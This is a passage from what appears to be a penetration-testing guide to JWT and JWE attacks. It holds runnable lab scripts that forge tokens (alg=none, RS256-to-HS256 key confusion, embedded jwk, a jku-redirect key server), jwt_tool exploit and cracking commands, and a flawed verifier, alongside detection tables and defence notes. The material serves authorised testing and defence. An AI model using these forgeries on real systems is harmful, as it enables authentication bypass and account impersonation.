  result. Mechanism to test: full confusion battery, plus tokens signed
  with the *certificate* where a secret is expected and vice versa.
- **Key-confusion via `kid` in jose-style APIs (CVE-2022-21449 pattern,
  "Psychic Signatures").** That specific flaw was in Java's ECDSA
  verification: an ECDSA signature with `r` and `s` both zero verified as
  valid for any key, because the implementation failed to check the
  range. The JWT-relevant lesson generalises: for ES256 tokens, always
  test the all-zero signature (base64url of 64 zero bytes) and signatures
  with zeroed halves. Any ECDSA verifier that skips range checks falls to
  a signature you can construct with no key at all.
- **Critical-header (`crit`) ignorance.** RFC 7515 section 4.3/5.2
  requires verifiers to reject tokens whose `crit` header lists
  extensions they do not understand. Verifiers that ignore `crit` can be
  fed extension headers (historically, experimental parameters that alter
  verification) the security review never saw. Test: add
  `"crit":["exp"]` with a duplicated/odd `exp` placement and observe
  whether processing changes at all; a verifier that never reacts to
  `crit` is non-conformant and worth flagging even without a full bypass.

## Deep dive: token structure attacks

These attacks target the layers around the signature: JSON parsing,
compression, and claim-set handling. They matter most in multi-component
systems (gateway + application + microservices) where two parsers see the
same token differently.

### Duplicate claims and JSON duplicate keys

JSON objects with duplicate keys are legal to write and undefined to
read: RFC 8259 notes names "SHOULD be unique" and parsers differ —
first-wins, last-wins, error, or merge. If the gateway's authorisation
check parses the payload with a last-wins parser and the application's
identity code uses a first-wins parser (or vice versa), a payload like
`{"sub":"test-acct-01","sub":"test-acct-02"}` is two different identities
in one token. The signature, if you have any working signing path (weak
secret, confusion, your own tenant's key), covers the raw bytes — both
parsers verify the same bytes and disagree about the meaning.

Test procedure:

1. Requires a working signing path; without one, record this family as
   blocked-by-signature and move on.
2. Sign payloads with duplicated `sub`, `role`, `aud`, and `exp` keys,
   hand-built as raw JSON strings (libraries will not emit duplicates).
3. Send each to endpoints behind different components (gateway-fronted
   vs. direct service port, if in scope) and record which identity each
   component acted on — response bodies, audit-log identities in your
   test accounts' activity views, and error messages are the tell.
4. A split result — one component logging acct-01 while another serves
   acct-02's data — is a parser-differential finding even if neither
   component is "wrong" alone.

### Claim smuggling via encoding differentials

- **Nested JSON as string:** a claim whose value is a JSON string
  (`"scope":"[\"admin\"]"`) that a downstream component re-parses as
  structured data. Test where one service passes claims onward as headers
  or into a second token.
- **Type confusion:** `role` as a string `"admin"` vs. array
  `["admin"]` vs. object; `aud` as string vs. array is the classic —
  verifiers that check `expected_aud in aud_claim` with Python substring
  semantics accept `"aud":"not-admin-service"` style near-matches when
  the check is a string-contains rather than an equality/membership test.
  Test `aud` values that *contain* the expected audience as a substring.
- **Numeric edge claims:** `exp` as a string, as a float with fractional
  seconds, as a value beyond 32-bit range, or negative. Each probes a
  different comparison implementation; acceptance of a string `exp` means
  the comparison never ran as a number.
- **Unicode normalisation:** identifiers containing characters that
  normalise differently across layers (full-width forms, combining
  marks) where the token's `sub` is matched against an account store by
  a normalising comparison in one layer and an exact one in another.

### zip=DEF decompression issues

RFC 7516 defines the `zip` header for JWE, and some JWS stacks borrowed
it for payload compression. A verifier that inflates before (or without)
signature verification exposes a decompression bomb surface: a small
token expanding to hundreds of megabytes of JSON. Test only for
existence, in a lab or with explicit scope approval: a token whose
payload is a highly compressible repeated claim, observing memory/latency
behaviour at proof-of-concept scale, never at denial-of-service scale.
The finding to report is "decompression occurs before authentication and
without a size cap", which is an availability flaw in the verifier's
design, demonstrated at minimal size.

## Deep dive: JWE attacks (survey-plus)

Encrypted tokens (JWE, RFC 7516) appear as five base64url segments. The
attack surface differs from JWS: the goal shifts from forging a signature
to decrypting content, or making the server decrypt attacker-chosen
content and behave observably differently.

| Class | Mechanism | Operator test |
|---|---|---|
| RSA1_5 padding oracle (legacy) | `alg: RSA1_5` uses PKCS#1 v1.5 encryption of the content-encryption key. A server whose error/timing behaviour distinguishes "padding invalid" from "padding valid, later failure" is a Bleichenbacher oracle: adaptive chosen-ciphertext queries recover the CEK, and with it the plaintext — and the ability to encrypt arbitrary replacement tokens. | Send tokens with mutated encrypted-key segments and classify responses (status, error string, timing over repeated samples). Any stable three-way distinction (padding error / MAC error / success) is oracle evidence. Report the oracle; full decryption is a lab demonstration, not a field requirement. |
| PBES2 parameter abuse | `alg: PBES2-HS256+A128KW` derives the key-encryption key from a password with PBKDF2 using token-supplied `p2s` (salt) and `p2c` (iteration count). A token with an enormous `p2c` forces the server to burn CPU per verification attempt — unauthenticated work amplification. | One token with a moderately raised `p2c` and latency measurement vs. baseline proves the parameter is honoured and uncapped. Do not send production-scale values outside a lab. |
| Unencrypted-key / `alg: dir` confusion | If a verifier accepts `alg: dir` (direct CEK use) or `alg: none`-equivalents in the JWE header where the deployment expects RSA-OAEP, the "encrypted key" segment semantics change entirely. | Header mutations mirroring the JWS alg battery, adapted to the five-segment form. |
| Key-wrap downgrade | Accepting `A128KW` with a known/weak KEK, or `RSA1_5` alongside `RSA-OAEP`, reintroduces the weaker primitive's attacks. | Enumerate which `alg`/`enc` pairs the verifier accepts by error classification; an accepted legacy pair is the finding. |
| Compression + encryption (`zip`) | Inflate-before-decrypt ordering errors and the same bomb surface as the JWS case. | As above, minimal scale. |

Boundary discipline: JWE oracles need many requests to fully exploit.
Establishing the oracle's existence with a few dozen classified requests
is the assessment deliverable; running a full Bleichenbacher recovery
against a production service is out of scope unless the engagement says
otherwise in writing.

## Deep dive: token lifecycle abuse

A perfectly verified token can still be abused if the lifecycle around
it is broken. These tests need no forgery at all — only genuine tokens
and patience.

| Abuse | Test | Failure it proves |
|---|---|---|
| No-exp acceptance | Present a genuine token after its `exp` (wait it out for short-lived tokens; for long-lived ones, this pairs with any signing path to mint an already-"expired" token and test the check directly) | Expiry not enforced on this validator |
| exp present but ignored per-service | Same expired token across every sibling service | Validation differs per service; the weakest validator defines the real lifetime |
| Refresh without rotation | Use the same refresh token twice, sequentially | Rotation absent: a stolen refresh token is a permanent credential |
| Refresh reuse without detection | Rotate once (old token invalidated by use), then replay the *old* token | Reuse detection absent: RFC 8725 section 4.2.2 / OAuth Security BCP expects the whole token family to be revoked on reuse |
| Refresh/access interchange | Present the refresh token as a Bearer access token and vice versa | `typ`/token-use not enforced |
| Audience confusion across services | Token minted for service A presented to service B, both under one issuer | `aud` not checked per service; lateral movement by design |
| Issuer confusion | Token from a *different* tenant/IdP that shares the JWKS URL pattern or signing keys (multi-tenant SaaS) presented to the target tenant | `iss` not pinned to the tenant; cross-tenant forgery with legitimately signed tokens |
| Token fixation | If any flow lets a client *propose* a session/JWT identifier (or a login CSRF sets a token the attacker chose), fixate a token on your own browser, then have the victim flow bind it to a real login | Session fixation transplanted to JWT: the post-login identity rides an attacker-known token |
| Sidejacking window | Capture is out of scope on real networks; instead assess the preconditions: token sent over any plaintext hop, token in URL, token stored in `localStorage` (readable by any XSS), cookie without `Secure`/`HttpOnly` | Theft feasibility; pair with the no-revocation finding to show a stolen token cannot be killed |
| Logout/password-change survival | Genuine token used after logout, after password change, after admin-forced reset | No revocation, version claim, or denylist: "logout" is cosmetic for API tokens |

Sidejacking vs. fixation, kept distinct in reports: sidejacking is
*stealing* a token the victim's client legitimately holds (defence:
transport and storage hygiene, short lifetimes, sender-constraining such
as DPoP or mTLS binding). Fixation is *implanting* a token the attacker
already knows into the victim's flow (defence: always mint a fresh token
server-side at authentication, never accept client-supplied token
identifiers). They have different fixes; conflating them produces
remediation advice that fixes neither.

## Deep dive: key management assessment

Forging is one way in; the key infrastructure itself is the other.
Assess it as its own workstream.

**JWKS endpoint issues.**

- Fetch `/.well-known/jwks.json` and the OpenID discovery document
  (`/.well-known/openid-configuration`) and compare: does the advertised
  `jwks_uri` match where keys actually live, and do the two ever
  disagree (a stale discovery document pointing at a decommissioned,
  re-registerable host is a takeover of the signing trust root)?
- Check for keys with no `kid`, duplicate `kid` values across different
  key material, `use` fields missing or wrong (`enc` keys accepted for
  signature verification), and EC keys with suspicious parameters
  (wrong curve for the advertised `alg`).
- Check cache behaviour: how long do *verifiers* cache the JWKS? An
  unknown-`kid` token should trigger a refetch in a healthy deployment;
  if it never does, rollover and revocation both lag by the cache TTL.
- Check whether the JWKS is served over HTTPS with sane caching headers,
  and whether a staging JWKS (same path on a staging host) shares keys
  with production.

**kid directory traversal as a key-management failure.** The traversal
attack in the Techniques section is possible only because keys are
addressed by an attacker-influenced string into a filesystem or store
with no canonicalisation. During assessment, enumerate what the key
store actually is: files on disk (traversal in scope), a database
(SQLi in scope), or an in-memory map (only unknown-kid behaviour in
scope). The remediation differs per store, and the report must name the
right one.

**Key rollover windows.**

- During rollover, two keys are valid simultaneously. Test whether the
  *old* key remains accepted long after the new key is published —
  request the JWKS over the engagement and diff `kid` sets; a retired
  key that never leaves the set is a permanent second door, and if the
  old private key was retired *because* of suspected compromise, it is
  the finding.
- Test algorithm rollover the same way: an issuer migrating RS256 to
  ES256 that keeps accepting RS256 with the old key has kept every
  RS256 attack in this skill alive.
- Test emergency revocation: if a test key is "revoked" by the operator
  mid-engagement (arrange this with the client), measure how long
  verifiers keep accepting its tokens. That propagation delay is a
  reportable number.

**Key provenance questions for the report:** where does the private key
live (HSM/KMS, file, environment variable, source repository history),
who can read it, is the same key shared across environments or sibling
products, and is there a documented rotation that has ever actually been
executed. A key that has never been rotated since the first commit of
the project is a finding even when no forgery succeeded.

## Lab scripts: inspection and forging against a local IdP

The scripts below are complete and runnable against a lab identity
provider on `http://127.0.0.1:8080` that issues HS256 and RS256 tokens,
publishes a JWKS at `/.well-known/jwks.json`, and protects
`GET /api/me`. They build their own test tokens; the only external input
is a genuine token you captured from the lab IdP for your test account,
passed as an argument. Dependencies: `pip install pyjwt cryptography requests`.

### Script 1 — inspect a token and the issuer's keys

```python
#!/usr/bin/env python3
"""Inspect a JWT and its issuer's JWKS. No verification is performed;
this maps exactly what the verifier will be working with."""
import base64
import json
import sys

import requests

ISSUER = "http://127.0.0.1:8080"
JWKS_URL = ISSUER + "/.well-known/jwks.json"


def b64url_decode(segment: str) -> bytes:
    return base64.urlsafe_b64decode(segment + "=" * (-len(segment) % 4))


def main() -> None:
    token = sys.argv[1]
    header_b64, payload_b64, signature_b64 = token.split(".")
    header = json.loads(b64url_decode(header_b64))
    payload = json.loads(b64url_decode(payload_b64))
    print("HEADER :", json.dumps(header, indent=2))
    print("PAYLOAD:", json.dumps(payload, indent=2))
    print("SIGLEN :", len(b64url_decode(signature_b64)), "bytes")

    jwks = requests.get(JWKS_URL, timeout=5).json()
    for key in jwks.get("keys", []):
        match = "  <-- matches token kid" if key.get("kid") == header.get("kid") else ""
        print(f"JWKS key: kid={key.get('kid')} kty={key.get('kty')} "
              f"use={key.get('use')} alg={key.get('alg')}{match}")


if __name__ == "__main__":
    main()
```

### Script 2 — forgery battery against the lab IdP

Each function builds one attack token and submits it; the runner prints
the status code per variant so the accept/reject map is the output.

```python
#!/usr/bin/env python3
"""Forgery battery against the lab IdP at http://127.0.0.1:8080.
Variants: alg=none, RS256->HS256 confusion, embedded jwk, jku redirect.
Impersonation target is the operator's own second lab account."""
import base64
import json

import jwt  # PyJWT
import requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from jwt.algorithms import RSAAlgorithm

ISSUER = "http://127.0.0.1:8080"
PROTECTED = ISSUER + "/api/me"
ATTACKER_JWKS = "http://127.0.0.1:9000/jwks.json"  # served by Script 3

CLAIMS = {"sub": "test-acct-02", "role": "admin", "iss": ISSUER,
          "aud": "lab-api", "exp": 4102444800}  # exp = 2100-01-01


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def raw_token(header: dict, claims: dict, signature: str = "") -> str:
    h = b64url(json.dumps(header, separators=(",", ":")).encode())
    p = b64url(json.dumps(claims, separators=(",", ":")).encode())
    return f"{h}.{p}.{signature}"


def probe(name: str, token: str) -> None:
    r = requests.get(PROTECTED, headers={"Authorization": f"Bearer {token}"},
                     timeout=5)
    verdict = "ACCEPTED" if r.status_code == 200 else "rejected"
    print(f"{name:28s} -> HTTP {r.status_code} ({verdict})")


def none_variant() -> str:
    return raw_token({"alg": "none", "typ": "JWT"}, CLAIMS)


def confusion_variant() -> str:
    """Sign HS256 using the lab IdP's RSA public key (PEM bytes) as the
    HMAC secret — the classic RS256->HS256 key-type confusion."""
    jwks = requests.get(ISSUER + "/.well-known/jwks.json", timeout=5).json()
    jwk = next(k for k in jwks["keys"] if k.get("kty") == "RSA")
    public_key = RSAAlgorithm.from_jwk_data(jwk)
    pem = public_key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    return jwt.encode(CLAIMS, pem, algorithm="HS256",
                      headers={"kid": jwk.get("kid")})


def embedded_jwk_variant() -> str:
    """Sign RS256 with a fresh key pair and embed the public key in the
    token's own jwk header."""
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    public_jwk = json.loads(RSAAlgorithm.to_jwk(private_key.public_key()))
    return jwt.encode(CLAIMS, private_key, algorithm="RS256",
                      headers={"jwk": public_jwk})


def jku_variant() -> str:
    """Sign RS256 with a fresh key pair whose public half is hosted at
    ATTACKER_JWKS (Script 3), and point the token's jku header at it."""
    private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    return jwt.encode(CLAIMS, private_key, algorithm="RS256",
                      headers={"jku": ATTACKER_JWKS, "kid": "attacker-key-1"})


if __name__ == "__main__":
    probe("alg=none", none_variant())
    probe("RS256->HS256 confusion", confusion_variant())
    probe("embedded jwk", embedded_jwk_variant())
    probe("jku redirect", jku_variant())
```

### Script 3 — attacker JWKS server for the jku test

The key in this JWKS must be the public half of the key pair Script 2's
`jku_variant` generated; for a repeatable lab run, generate one pair,
save the private key to `attacker-key.pem`, and have both scripts load
it. The minimal server below serves a pre-built `jwks.json` file and
logs every fetch — the log line is your SSRF/trust evidence.

```python
#!/usr/bin/env python3
"""Serve a static JWKS on 127.0.0.1:9000 and log every fetch.
Build jwks.json once from your lab key pair with:
  python3 -c "import json; from jwt.algorithms import RSAAlgorithm; \
from cryptography.hazmat.primitives.serialization import load_pem_private_key; \
k = load_pem_private_key(open('attacker-key.pem','rb').read(), None); \
jwk = json.loads(RSAAlgorithm.to_jwk(k.public_key())); \
jwk.update({'kid': 'attacker-key-1', 'use': 'sig', 'alg': 'RS256'}); \
json.dump({'keys': [jwk]}, open('jwks.json', 'w'), indent=2)"
"""
import http.server
import functools

Handler = functools.partial(http.server.SimpleHTTPRequestHandler,
                            directory=".")
http.server.ThreadingHTTPServer(("127.0.0.1", 9000), Handler).serve_forever()
```

Run order: start Script 3 in one terminal, run Script 1 against a
genuine lab token to map the issuer, then Script 2 for the battery.
Every `ACCEPTED` line is a reproducible finding against the lab build;
run the same battery after each verifier fix as the retest.

## jwt_tool: real operating modes

jwt_tool (ticarpi/jwt_tool) is the standard single-purpose CLI for this
work. The modes that matter, with their actual flags:

```bash
# Decode and fingerprint a token (also fingerprints likely hashcat mode)
TOKEN='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ0ZXN0LWFjY3QtMDIiLCJyb2xlIjoidXNlciJ9.gtqRWTFzLXgWQVwekJIDi1Zh_yA2P6rmA1KEz8k2cRU'
python3 jwt_tool.py "$TOKEN"

# Tamper mode: interactive claim/header editing, re-signs with a key you
# supply with -p (password/secret) or -pr (private key file)
python3 jwt_tool.py "$TOKEN" -T
python3 jwt_tool.py "$TOKEN" -T -p 'your-256-bit-secret'

# Exploit: alg=none attack — emits none variants of the token
python3 jwt_tool.py "$TOKEN" -X a

# Exploit: null signature — strips the signature, keeps the original alg
python3 jwt_tool.py "$TOKEN" -X n

# Exploit: key confusion (RS->HS) — needs the target's public key file
python3 jwt_tool.py "$TOKEN" -X k -pk lab-public.pem

# Inject claims non-interactively and sign the result with a known
# secret (lab work): -I selects inject mode, -pc/-pv set payload claims
python3 jwt_tool.py "$TOKEN" -I -pc sub -pv test-acct-02 -pc role -pv admin -S hs256 -p 'lab-secret'

# Crack mode with a dictionary (see the cracking deep dive above)
python3 jwt_tool.py "$TOKEN" -C -d /usr/share/wordlists/rockyou.txt
```

Mode discipline: `-X a` and `-X n` output candidate tokens — they do not
send them. Each emitted variant still goes through your mutation log and
one-at-a-time submission, because jwt_tool emits several encodings and
only the per-variant responses tell you which parser layer reacted.
`-X k` tries the public key in the encodings it knows; if it fails, the
manual byte-format iteration in the confusion deep dive above is the
fallback, not a dead end.

## Detection & defence per attack class

For the report's remediation section, map each confirmed class to its
specific control. "Use a maintained library" is the precondition, never
the whole fix.

| Attack class | Detection signal in logs/telemetry | Defence (specific) |
|---|---|---|
| alg=none | Tokens arriving with `"alg":"none"` in decoded header telemetry; spikes in 401s with algorithm errors | Server-side algorithm allow-list of exactly one expected value; reject `none` unconditionally (RFC 8725 §3.1) |
| RS→HS confusion | HS* tokens presented to an asymmetric issuer's endpoints | Type keys per algorithm; the verifier's key object must be bound to one `alg`, and the allow-list set in configuration, never read from the header (RFC 8725 §3.1–3.2) |
| Embedded `jwk` | Any token carrying a `jwk` header at a public API | Reject tokens with `jwk` headers unless the deployment is one of the narrow rollover designs that require it |
| `jku`/`x5u` abuse | Outbound fetches from the auth service to non-issuer hosts; tokens carrying URL headers | Disable header-driven key fetching; if required, exact host allow-list, HTTPS only, no redirect following, fetched `kid` must match expected set (RFC 8725 §3.2) |
| kid injection | kid values containing quotes, `../`, or shell metacharacters in auth logs | Treat kid as an opaque lookup into a fixed in-memory key map; parameterise any database lookup; never build file paths or commands from it |
| Weak secret | Offline: none — this is why rotation and entropy are preventive | ≥256-bit randomly generated secret per environment, in a secrets manager, rotated on schedule and on suspicion (RFC 8725 §3.2/§5) |
| Verification-skip bugs (decode used as verify, fail-open handlers) | Forged-token canary suite in CI suddenly passing | One verification entry point; decode-only APIs banned in auth paths by lint/review; exceptions in verification must deny |
| Duplicate-key / parser differentials | Gateway and service disagreeing on token identity in audit logs | One canonical verifier at the trust boundary; reject payloads with duplicate keys at parse time |
| Lifecycle abuse (replay, no revocation) | Same refresh token presented twice; tokens used after logout events | Refresh rotation with reuse detection and family revocation; short access lifetimes; denylist or token-version claim for logout/password change (RFC 8725 §4) |
| JWE oracles | High volumes of decryption failures with distinguishable error classes from one source | Remove RSA1_5; uniform error responses and constant behaviour for all decryption failures; rate-limit verification failures |

### RFC 8725 checklist for the verifier under test

Walk the target's verification against the Best Current Practice
directly; each item is a yes/no the evidence should answer:

- [ ] Algorithms are allow-listed in server configuration; the header
  cannot select a different one (§3.1).
- [ ] Keys are typed: a key established for one algorithm cannot be used
  for another, and symmetric/asymmetric confusion is structurally
  impossible (§3.1–3.2).
- [ ] `jku`/`x5u` are either ignored or restricted to allow-listed HTTPS
  issuer hosts; embedded `jwk` is rejected (§3.2).
- [ ] The application uses the specific signing method it expects, not
  "any method this issuer ever uses" (§3.1).
- [ ] `iss` is validated against an exact expected value; `aud` is
  validated per-service; `exp`/`nbf` are always checked (§3.3/§5).
- [ ] Tokens are not accepted across types: access, ID, and refresh
  tokens are distinguished by `typ` or equivalent and enforced (§3.3).
- [ ] Symmetric secrets, where used, are strong, per-environment, and
  never the value from any example or default (§3.2).
- [ ] Sensitive data is absent from payloads, and tokens are transported
  and stored so theft windows are minimal (§5).

## Evidence & reporting

> [!TIP]
> Structure every result as Evidence -> Finding -> Path.

Evidence:

- The genuine token's decoded header and payload, redacted to show structure
  and claims without exposing a live credential.
- The mutation log: each variant sent, the endpoint, and the response.
- The paired responses: genuine token accepted, corrupted token rejected,
  forged token accepted. The three together prove the verification gap.
- For cracked secrets: the token type, the wordlist category, and the time to
  crack, with the secret itself handled per the data rules.
- For jku or x5u: your server log showing the target fetching your key set.

Finding:

- Name the exact verification failure: algorithm not pinned, key type
  confusion, attacker-controlled key source, weak secret, or unvalidated
  claim.
- State the impact in account terms: which test account was impersonated or
  elevated, and what the forged token could reach.
- Identify every service that accepted the forged token; shared verification
  flaws multiply impact.
- Separate the forgery finding from any sensitive-data-in-token finding.

Path:

- Give the minimal reproduction: take test token, apply this mutation, send
  to this endpoint, observe this response.
- Give the remediation path: the specific library setting, key-handling
  change, or claim check that closes the hole.
- Give the retest recipe: the same forged token must be rejected with a
  signature or claim error after the fix, while genuine tokens still work.

Report hygiene:

- Redact signatures and secrets in shared reports; keep full tokens only in
  the engagement's secure evidence store.
- Never report "token can be decoded" as a vulnerability. Report what a
  forged or modified token achieved.
- State negative results for the major families you tested. A server that
  pins its algorithm and rejects none cleanly deserves that on the record.

## Defence notes

- Pin the algorithm in server configuration. The token header must never
  choose the verification method.
- Use asymmetric signing for tokens that multiple services verify, and keep
  private keys in a managed key store with rotation.
- Bind each kid to one key of one type, and reject unknown or mismatched key
  identifiers.
- Never fetch key material from token-supplied URLs. jku and x5u must be
  disabled or restricted to an exact allowlist of issuer domains.
- Use long, randomly generated secrets for symmetric signing, unique per
  environment, stored in a secrets manager, and rotated on suspicion.
- Validate every claim on every request: signature, exp, nbf, iss, aud, typ,
  and the subject's current standing.
- Keep lifetimes short, rotate refresh tokens with reuse detection, and
  provide revocation for logout, password change, and incident response.
- Validate tokens identically in every service; share one hardened
  verification library or verify at a single trusted gateway.
- Put no sensitive data in the payload. Treat the payload as public.
- Deliver tokens in Authorization headers over TLS, store them in memory or
  in protected cookies, and never place them in URLs.
- Log verification failures with the failure reason, and alert on spikes in
  signature errors, algorithm rejections, and unknown kid values.
- Test the verifier in CI with a fixed suite of forged tokens: none,
  confusion, wrong key, expired, wrong audience, and wrong type must all be
  rejected on every release.

## Common mistakes

- Pasting live tokens into public online decoders and leaking credentials.
- Reporting decodability or visible claims as a critical finding by itself.
- Concluding the confusion attack fails after trying only one public-key
  byte format.
- Changing several claims at once and learning nothing from a rejection.
- Testing forgery against only the main API while a sibling service accepts
  the token.
- Impersonating a real user when a test account would prove the same flaw.
- Submitting candidate secrets to the live login endpoint instead of cracking
  offline.
- Forgetting refresh, ID, and legacy token types while testing only the
  access token.
- Ignoring kid and jku because the algorithm tests came back clean.
- Claiming a secret is strong because one wordlist missed it.
- Losing the mutation log, making the finding impossible to reproduce or
  retest.
- Recommending "use a library" without naming the exact configuration change
  the failing verifier needs.

## Worked walkthrough

Authorized lab only: a tester-built local verifier with a known
weak secret, exercised entirely on loopback. The goal is one
complete pass — issue a token, then prove which forgeries the
verifier wrongly accepts and which it correctly rejects.

> [!NOTE]
> Everything below is standard-library Python with lab-only
> keys and marker claims. No real issuer, token, or account is
> involved, and nothing leaves the test machine.

### Step 1 — Build the lab verifier

Save as `lab_jwt.py`. It issues an HS256 token for a lab user
and verifies tokens the way a careless implementation might:
it trusts the `alg` header enough to accept `none`, which is
exactly the flaw the walkthrough demonstrates and then fixes.

```python
#!/usr/bin/env python3
"""Lab JWT issuer/verifier: intentionally flawed, then fixed."""
import base64
import hashlib
import hmac
import json
import sys
import time

SECRET = b"lab-secret-001"  # lab only; weak by design

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def b64url_decode(text: str) -> bytes:
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))

def issue(sub: str, role: str) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"iss": "lab-idp", "sub": sub, "role": role,
               "exp": int(time.time()) + 3600}
    signing = (b64url(json.dumps(header).encode()) + "." +
               b64url(json.dumps(payload).encode()))
    sig = hmac.new(SECRET, signing.encode(), hashlib.sha256).digest()
    return signing + "." + b64url(sig)

def verify_flawed(token: str) -> dict:
    head_b64, payload_b64, sig_b64 = token.split(".")
    header = json.loads(b64url_decode(head_b64))
    if header.get("alg") == "none":
        return json.loads(b64url_decode(payload_b64))  # the flaw
    signing = f"{head_b64}.{payload_b64}"
    expected = hmac.new(SECRET, signing.encode(),
                        hashlib.sha256).digest()
    if not hmac.compare_digest(expected, b64url_decode(sig_b64)):
        raise ValueError("bad signature")
    return json.loads(b64url_decode(payload_b64))

def verify_fixed(token: str) -> dict:
    head_b64, payload_b64, sig_b64 = token.split(".")
    header = json.loads(b64url_decode(head_b64))
    if header.get("alg") != "HS256":  # algorithm pinned by verifier
        raise ValueError("unexpected alg")
    signing = f"{head_b64}.{payload_b64}"
    expected = hmac.new(SECRET, signing.encode(),
                        hashlib.sha256).digest()
    if not hmac.compare_digest(expected, b64url_decode(sig_b64)):
        raise ValueError("bad signature")
    claims = json.loads(b64url_decode(payload_b64))
    if claims.get("iss") != "lab-idp" or claims.get("exp", 0) < time.time():
        raise ValueError("bad iss/exp")
    return claims

if __name__ == "__main__":
    token = issue("lab-user", "reader")
    print("issued:", token)
    print("flawed verifier:", verify_flawed(token))
    print("fixed verifier:", verify_fixed(token))
    sys.exit(0)
```

```bash
python3 lab_jwt.py
```

### Step 2 — Forgery battery against the lab verifier

Save as `forge_lab.py`. Each forgery carries a marker claim so
acceptance is unambiguous in the output.

```python
#!/usr/bin/env python3
"""Forgery battery against the lab verifier in lab_jwt.py."""
import json

from lab_jwt import b64url, issue, verify_fixed, verify_flawed

def none_token(role: str) -> str:
    header = {"alg": "none", "typ": "JWT"}
    payload = {"iss": "lab-idp", "sub": "attacker",
               "role": role, "marker": "CANARY-JWT-001"}
    return (b64url(json.dumps(header).encode()) + "." +
            b64url(json.dumps(payload).encode()) + ".")

def tampered_token() -> str:
    head, _payload, sig = issue("lab-user", "reader").split(".")
    payload = {"iss": "lab-idp", "sub": "lab-user",
               "role": "admin", "marker": "CANARY-JWT-002"}
    return head + "." + b64url(json.dumps(payload).encode()) + "." + sig

for name, token in [("none-alg admin", none_token("admin")),
                    ("tampered role", tampered_token())]:
    for label, verify in [("flawed", verify_flawed),
                          ("fixed", verify_fixed)]:
        try:
            print(name, label, "ACCEPTED", verify(token))
        except Exception as exc:  # rejection is the expected result
            print(name, label, "rejected:", exc)
```

```bash
python3 forge_lab.py
```

Expected result: the flawed verifier accepts the `none` token
with the marker claim — the confirmed finding — while both
verifiers reject the tampered token, and the fixed verifier
rejects both forgeries. That contrast is the evidence: same
tokens, same secret, only the algorithm-pinning check differs.

### Step 3 — Weak-secret check, bounded

The lab secret is dictionary-weak by design. Demonstrate the
class without touching any real token: confirm the issued
token's signature verifies under a guessed secret from a tiny
lab wordlist, using the same HMAC comparison as the verifier.

```bash
python3 - <<'EOF'
from lab_jwt import issue, b64url_decode
import hashlib, hmac
token = issue("lab-user", "reader")
head, payload, sig = token.split(".")
for guess in [b"password", b"secret", b"lab-secret-001"]:
    mac = hmac.new(guess, f"{head}.{payload}".encode(),
                   hashlib.sha256).digest()
    print(guess, hmac.compare_digest(mac, b64url_decode(sig)))
EOF
```

Only the true lab secret matches. In a real assessment this
step is the offline-cracking workflow (hashcat mode 16500)
against a token the engagement authorises, with the wordlist
and rules recorded — never against production tokens outside
scope.

### Step 4 — Judge and clean up

| Observation | Judgement |
|---|---|
| `none` token accepted with marker claim | Algorithm-verification failure, critical class |
| Tampered payload rejected by both verifiers | Signature check itself is sound |
| Fixed verifier rejects both forgeries | Pinning `alg` + `iss`/`exp` closes the demonstrated hole |
| Lab secret guessable from a tiny list | Key-entropy failure; rotate to a random ≥256-bit secret |

Write Evidence -> Finding -> Path with the exact tokens
(marker claims make them safe to include), then delete the lab
scripts and tokens. Retest criterion for a real fix: the same
battery, run against the patched verifier, rejects every
forgery while legitimate tokens still verify.

## Self-check

- [ ] Target, scope, permission, and test accounts recorded before testing.
- [ ] Genuine tokens collected for every account level and token type.
- [ ] Header and claims fully decoded and mapped locally.
- [ ] Baseline accept and corrupted-token reject responses recorded.
- [ ] none algorithm and its spelling variants tested on every validator.
- [ ] RS256-to-HS256 confusion tested with multiple public-key formats.
- [ ] kid traversal, injection, empty, and unknown variants tested.
- [ ] jku and x5u redirection tested with an engagement-owned key server.
- [ ] Default and target-derived secrets tried; offline cracking time-boxed.
- [ ] Every claim tested individually, with a per-claim results matrix.
- [ ] Cross-service, cross-environment, and token-type confusion tested.
- [ ] Impact proven only with test accounts, with one accepted forged call.
- [ ] Findings structured as Evidence -> Finding -> Path, tokens redacted.
- [ ] Defence notes mapped to the exact verification failure found.

## Sources & references

- RFC 7519 — JSON Web Token (JWT). The base specification: claims,
  compact serialisation, and the registered claim names (`iss`, `sub`,
  `aud`, `exp`, `nbf`, `iat`, `jti`).
  https://www.rfc-editor.org/rfc/rfc7519
- RFC 8725 — JSON Web Token Best Current Practices. The normative
  defence reference for this skill: algorithm allow-listing, key typing,
  `jku`/`x5u` restrictions, and lifecycle guidance.
  https://www.rfc-editor.org/rfc/rfc8725
- RFC 7515 — JSON Web Signature (JWS). Header parameters (`alg`, `jku`,
  `jwk`, `kid`, `x5u`, `x5c`, `crit`) and the signing/verification model
  every confusion attack abuses.
  https://www.rfc-editor.org/rfc/rfc7515
- RFC 7516 — JSON Web Encryption (JWE). Five-part compact form, `alg`/
  `enc` key management modes (RSA1_5, RSA-OAEP, PBES2, key wrapping),
  and the `zip` parameter.
  https://www.rfc-editor.org/rfc/rfc7516
- RFC 7517 — JSON Web Key (JWK). Key representation and JWKS set format
  used by issuer discovery endpoints.
  https://www.rfc-editor.org/rfc/rfc7517
- RFC 7518 — JSON Web Algorithms (JWA). The algorithm registry
  (HS256/384/512, RS256, ES256, RSA1_5, PBES2) and its implementation
  requirements.
  https://www.rfc-editor.org/rfc/rfc7518
- OWASP Cheat Sheet Series — JSON Web Token Cheat Sheet for Java.
  Practical implementation guidance on storage, validation, and the
  none-algorithm and weak-secret failure modes.
  https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html
- jwt_tool (ticarpi) — documentation and source for the `-T`, `-X a`,
  `-X n`, `-X k`, `-C`, and `-S` modes used in this skill.
  https://github.com/ticarpi/jwt_tool
- hashcat — mode 16500 (JWT) documentation and example hashes, for the
